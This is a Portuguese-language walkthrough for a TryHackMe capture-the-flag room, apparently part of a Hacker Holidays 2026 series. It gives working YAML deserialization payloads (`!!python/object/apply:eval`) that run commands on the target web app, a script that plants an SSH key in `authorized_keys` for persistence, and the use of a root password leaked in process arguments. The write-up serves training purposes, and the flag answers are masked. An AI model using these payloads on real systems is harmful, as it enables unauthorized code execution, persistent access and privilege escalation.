# Dia 5 - Beach Bar

Guia da sala [Beach Bar](https://tryhackme.com/room/hh-beachbar-d849f7f7). A aplicação do jukebox permite importar playlists YAML com um carregador inseguro. A execução como `bartender` leva à primeira prova; um segredo exposto nos argumentos de um processo e reutilizado na conta `root` leva à segunda.

## 1. Encontrar a entrada do jukebox

Inicie a Lab Machine e use uma Kali conectada à VPN:

```bash
export TARGET=10.x.x.x
nmap -Pn -sV -p 22,80 "$TARGET"
curl -s "http://$TARGET/login" | tail -35
```

O comentário HTML da página de login informa uma conta de demonstração. Entre com ela e guarde o cookie da sessão:

```bash
curl -s -c cookies.txt -b cookies.txt -L \
  -d 'username=COLE_O_USUARIO&password=COLE_A_SENHA' \
  "http://$TARGET/login" > dashboard.html
```

O painel oferece **Export** e **Import** de playlists YAML. Baixe o exemplo de `/export` e confirme o formato esperado.

## 2. Testar o carregamento YAML

O formulário de importação passa o texto a `yaml.load(..., Loader=yaml.Loader)`. Esse carregador permite construir objetos Python e executar expressões. Crie um arquivo de teste:

```bash
cat > payload.yml <<'EOF'
!!python/object/apply:eval ["__import__('subprocess').getoutput('id')"]
EOF
curl -s -b cookies.txt --data-urlencode 'playlist@payload.yml' \
  "http://$TARGET/import" | sed -n '/Loaded playlist/,/Queued/p'
```

A página deve mostrar a identidade `bartender`. Para ler a prova de usuário, substitua a expressão por uma leitura do arquivo identificado na conta:

```yaml
!!python/object/apply:eval ["open('/home/bartender/user.txt').read()"]
```

Envie o YAML da mesma forma e anote a flag exibida no resultado.

## 3. Identificar o segredo do processo privilegiado

Use a mesma execução controlada para consultar processos e permissões:

```yaml
!!python/object/apply:eval ["__import__('subprocess').getoutput('ps aux | grep jukeboxd; sudo -n -l')"]
```

O daemon `jukeboxd.py` roda como `root` e recebe `--stream-pass` na linha de comando. O argumento é visível a usuários locais. Anote o valor mostrado na **sua** instância; ele também autentica a conta `root`. O teste de `su` deve ser feito em um terminal interativo, pois uma tentativa de alimentar a senha por um processo Web sem terminal pode falhar.

Uma forma de obter esse terminal sem AttackBox é criar uma chave SSH temporária na Kali e adicioná-la à conta `bartender` por meio do YAML vulnerável. Gere a chave e prepare um payload com a chave pública:

```bash
ssh-keygen -q -t ed25519 -N '' -f ./beach_key
python3 - <<'PY'
import json
from pathlib import Path

key = Path('beach_key.pub').read_text().strip()
cmd = (
    'mkdir -p /home/bartender/.ssh; '
    f"printf '%s\\n' '{key}' >> /home/bartender/.ssh/authorized_keys; "
    'chmod 700 /home/bartender/.ssh; '
    'chmod 600 /home/bartender/.ssh/authorized_keys'
)
expr = f"__import__('subprocess').getoutput({cmd!r})"
Path('payload.yml').write_text(
    '!!python/object/apply:eval [' + json.dumps(expr) + ']\n'
)
PY
curl -s -b cookies.txt --data-urlencode 'playlist@payload.yml' \
  "http://$TARGET/import" > /dev/null
ssh -i ./beach_key bartender@"$TARGET"
```

Na sessão SSH, execute `su root` e forneça o valor observado em `--stream-pass`. Confirme com `id` antes de ler `/root/root.txt`. Envie a segunda flag e confirme 100% de progresso. Remova apenas a chave pública que você acrescentou a `authorized_keys` e encerre a Lab Machine.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | What is the user flag? | `THM{y4m...}` |
| 1 | 2 | What is the root flag? | `THM{cr3...}` |

## Arquivos auxiliares

Este guia não exige arquivos auxiliares do repositório.

[Voltar ao índice Hacker Holidays 2026](README.md)
